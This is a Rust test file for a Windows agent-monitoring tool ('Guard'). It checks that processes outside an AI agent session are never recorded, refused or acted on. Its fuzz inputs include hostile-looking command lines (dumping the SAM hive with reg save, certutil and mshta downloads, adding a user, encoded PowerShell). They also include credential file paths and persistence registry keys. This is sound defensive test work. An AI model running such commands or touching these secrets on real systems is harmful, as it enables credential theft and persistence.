//! The developer, and any process outside every session, is never refused,
//! told, recorded or acted on: whatever it does, Guard asks Windows for nothing
//! but reads, and writes no record.

mod common;

use common::*;
use windows_client::os::{
    Connection, Event, FileOp, FileTouch, HandleOpen, Integrity, LogonId, LogonKind, PipeTouch, ProcId, RegOp, RegTouch, Reported, ServiceChange, ServiceKind, Start,
};

/// A generator that gives the same sequences every run.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    fn below(&mut self, n: usize) -> usize {
        (self.next() % n as u64) as usize
    }

    fn pick<'a, T: ?Sized>(&mut self, items: &[&'a T]) -> &'a T {
        items[self.below(items.len())]
    }

    fn flip(&mut self) -> bool {
        self.next() & 1 == 1
    }
}

/// Programs, none of which starts a session: no agent's root, and nothing an
/// install chain is made of.
const IMAGES: &[&str] = &[
    r"C:\Windows\System32\schtasks.exe",
    r"C:\Windows\System32\mshta.exe",
    r"C:\Windows\System32\certutil.exe",
    r"C:\Windows\System32\reg.exe",
    r"C:\Windows\System32\cmdkey.exe",
    r"C:\Windows\System32\cmd.exe",
    r"C:\Users\dev\Temp\schtasks.exe",
    r"\\server\share\a.exe",
    r"\\?\C:\Windows\System32\sc.exe",
    r"\Device\HarddiskVolume3\Windows\System32\netsh.exe",
    r"C:\Users\dev\AppData\Local\x\tool.exe",
    "",
    "a.exe",
    "C:\\x\0\\y.exe",
];

const LINES: &[&str] = &[
    "",
    "schtasks /create /tn x /tr y",
    "mshta https://example.test/a.hta",
    "mshta javascript:close()",
    "certutil -urlcache -f https://example.test/a a",
    "reg save HKLM\\SAM sam.hive",
    "cmdkey /list",
    "cmd.exe /d /s /c \"node x.js\"",
    "powershell -EncodedCommand AAAA",
    "net user x y /add",
    "\"unclosed quote",
    "x\0y",
    "@response.rsp",
];

const NAMES: &[&str] = &[
    r"C:\Users\dev\.aws\credentials",
    r"C:\Users\dev\.ssh\id_ed25519",
    r"C:\Users\dev\AppData\Local\Microsoft\Vault\x\Policy.vpol",
    r"C:\Users\dev\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk",
    r"C:\Users\dev\NTUSER.DAT",
    r"C:\Windows\System32\config\SAM",
    r"C:\Users\dev\proj\main.rs",
    r"\\.\pipe\openssh-ssh-agent",
    r"\\?\C:\Users\dev\.aws\credentials",
    r"C:\Users\dev\.aws\credentials::$DATA",
    r"C:\Users\dev\.AWS\CREDENTIALS.",
    r"C:\Users\dev\Progra~1\x",
    "",
    "relative\\x",
    "C:\\x\0\\y",
];

const KEYS: &[&str] = &[
    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SAM\SAM\Domains",
    r"HKLM\SYSTEM\CurrentControlSet\Services\x",
    r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\x",
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\a.exe",
    r"HKCU\Software\Vendor\App",
    "",
    "HKLM\\x\0y",
];

fn long(rng: &mut Rng) -> String {
    let n = [10, 300, 40_000, 200_000][rng.below(4)];
    "a".repeat(n)
}

fn actor(rng: &mut Rng) -> ProcId {
    // The developer's own processes, one that nothing was told of, and the number 0.
    [SHELL, EXPLORER, id(7_000), ProcId { pid: 0, start: 0 }][rng.below(4)]
}

fn text(rng: &mut Rng, items: &[&str]) -> String {
    if rng.below(40) == 0 { long(rng) } else { rng.pick(items).to_owned() }
}

fn result(rng: &mut Rng) -> Reported {
    [Reported::Done, Reported::Denied, Reported::Unknown][rng.below(3)]
}

fn event(rng: &mut Rng, serial: &mut u32) -> Event {
    let who = actor(rng);
    match rng.below(12) {
        0 => {
            *serial += 1;
            Event::Start(Start {
                id: ProcId { pid: 20_000 + *serial, start: u64::from(*serial) },
                creator: who,
                named_parent: if rng.flip() { Some(actor(rng)) } else { None },
                image: text(rng, IMAGES),
                command_line: text(rng, LINES),
                read_whole: rng.below(4) != 0,
                integrity: [None, Some(Integrity::Medium), Some(Integrity::High), Some(Integrity::System)][rng.below(4)],
                logon: if rng.flip() { Some(LogonId(rng.next() % 5)) } else { None },
            })
        }
        1 => Event::Exit { id: if rng.flip() { who } else { ProcId { pid: 20_000 + (rng.next() % 2_000) as u32, start: rng.next() % 2_000 } } },
        2..=4 => {
            let op = [FileOp::Open, FileOp::Write, FileOp::Create, FileOp::Rename, FileOp::Delete][rng.below(5)];
            let names = (0..=rng.below(3)).map(|_| text(rng, NAMES)).collect();
            let to = if op == FileOp::Rename { vec![text(rng, NAMES)] } else { Vec::new() };
            Event::File(FileTouch { actor: who, op, names, to, result: result(rng) })
        }
        5 | 6 => {
            let op = [RegOp::Read, RegOp::Set, RegOp::Create, RegOp::Delete, RegOp::RenameKey("Run".into()), RegOp::RenameValue("x".into())][rng.below(6)].clone();
            Event::Registry(RegTouch { actor: who, op, key: text(rng, KEYS), value: if rng.flip() { Some(text(rng, &["", "x", "ImagePath", "Run"])) } else { None }, link: rng.below(5) == 0, result: result(rng) })
        }
        7 => Event::Pipe(PipeTouch { actor: who, name: text(rng, NAMES), result: result(rng) }),
        8 => Event::Service(ServiceChange { actor: who, kind: if rng.flip() { ServiceKind::Service } else { ServiceKind::Task }, name: text(rng, &["x", r"\x", r"a\b", ""]), image: text(rng, IMAGES) }),
        9 => Event::Handle(HandleOpen { actor: who, target: actor(rng), thread: rng.flip(), rights: rng.next() as u32, result: result(rng) }),
        10 => Event::Connect(Connection { actor: who, dest: text(rng, &["127.0.0.1", "devbox", "192.0.2.10", "::1", ""]), port: [22, 445, 3389, 5985, 80][rng.below(5)], tcp: rng.flip() }),
        _ => match rng.below(3) {
            0 => Event::JobEscape { id: who },
            1 => Event::Loss { events: rng.next() % 100 },
            _ => Event::Logon { id: LogonId(rng.next() % 5), kind: [LogonKind::Interactive, LogonKind::Remote, LogonKind::Service][rng.below(3)] },
        },
    }
}

/// Ten thousand sequences of every kind of event, none in a session, whatever
/// the programs, the files, the keys and the lines: nothing is recorded,
/// refused or told, no session is made, and Windows is asked for nothing but
/// reads. The sequences are the same on every run.
#[test]
fn ten_thousand_sequences_of_every_kind_of_event_by_the_developer_leave_no_trace() {
    let mut rng = Rng(0x5EED_0FDE_7E10_9E12);
    let mut os = fake();
    os.set_lost(0);
    let mut o = observer(os, false);
    let mut serial = 0;
    let mut kinds = [0usize; 12];
    for _ in 0..10_000 {
        let n = 1 + rng.below(6);
        for _ in 0..n {
            let e = event(&mut rng, &mut serial);
            let k = match &e {
                Event::Start(_) => 0,
                Event::Exit { .. } => 1,
                Event::File(_) => 2,
                Event::Registry(_) => 3,
                Event::Pipe(_) => 4,
                Event::Service(_) => 5,
                Event::Handle(_) => 6,
                Event::Connect(_) => 7,
                Event::JobEscape { .. } => 8,
                Event::Loss { .. } => 9,
                Event::Logon { .. } => 10,
            };
            kinds[k] += 1;
            o.os_mut().push(e).expect("fits");
        }
        while !o.pump(256).drained {}
    }
    assert!(kinds[..11].iter().all(|n| *n > 500), "every kind of event was made: {kinds:?}");
    assert!(o.log().records().is_empty(), "{:?}", o.log().records().first());
    let s = o.standing();
    assert_eq!((s.told, s.refused, s.holes, s.refuses, s.tells, s.ends, s.launched, s.unjudged, s.records_lost), (0, 0, 0, 0, 0, 0, 0, 0, 0));
    assert_eq!(o.sessions().sessions().count(), 0, "no session was made");
    assert!(o.os().only_read(), "{:?}", o.os().acts());
    for p in [SHELL, EXPLORER, id(7_000)] {
        assert_eq!(o.claim_of(p), None);
    }
}

/// With a session beside it, the developer's identical acts are still no one's
/// business, and the session's are recorded.
#[test]
fn the_developer_beside_a_session_is_still_left_alone() {
    let mut o = observer(fake(), false);
    let agent = agent_session(&mut o);
    let acts = |who: ProcId| {
        vec![
            start_from(30_000 + who.pid, who, r"C:\Windows\System32\schtasks.exe", "schtasks /create /tn x /tr y"),
            Event::File(FileTouch { actor: who, op: FileOp::Open, names: vec![r"C:\Users\dev\.aws\credentials".into()], to: Vec::new(), result: Reported::Done }),
            Event::Registry(RegTouch { actor: who, op: RegOp::Set, key: r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run".into(), value: Some("x".into()), link: false, result: Reported::Done }),
            Event::Connect(Connection { actor: who, dest: "127.0.0.1".into(), port: 3389, tcp: true }),
        ]
    };
    let mine = feed(&mut o, acts(SHELL));
    assert!(mine.is_empty());
    let theirs = feed(&mut o, acts(agent));
    assert_eq!(theirs.len(), 4);
    assert!(theirs.iter().all(|r| r.agent.as_ref().is_some_and(|t| t.root_token.key.pid == agent.pid)));
    assert!(o.os().only_read());
}
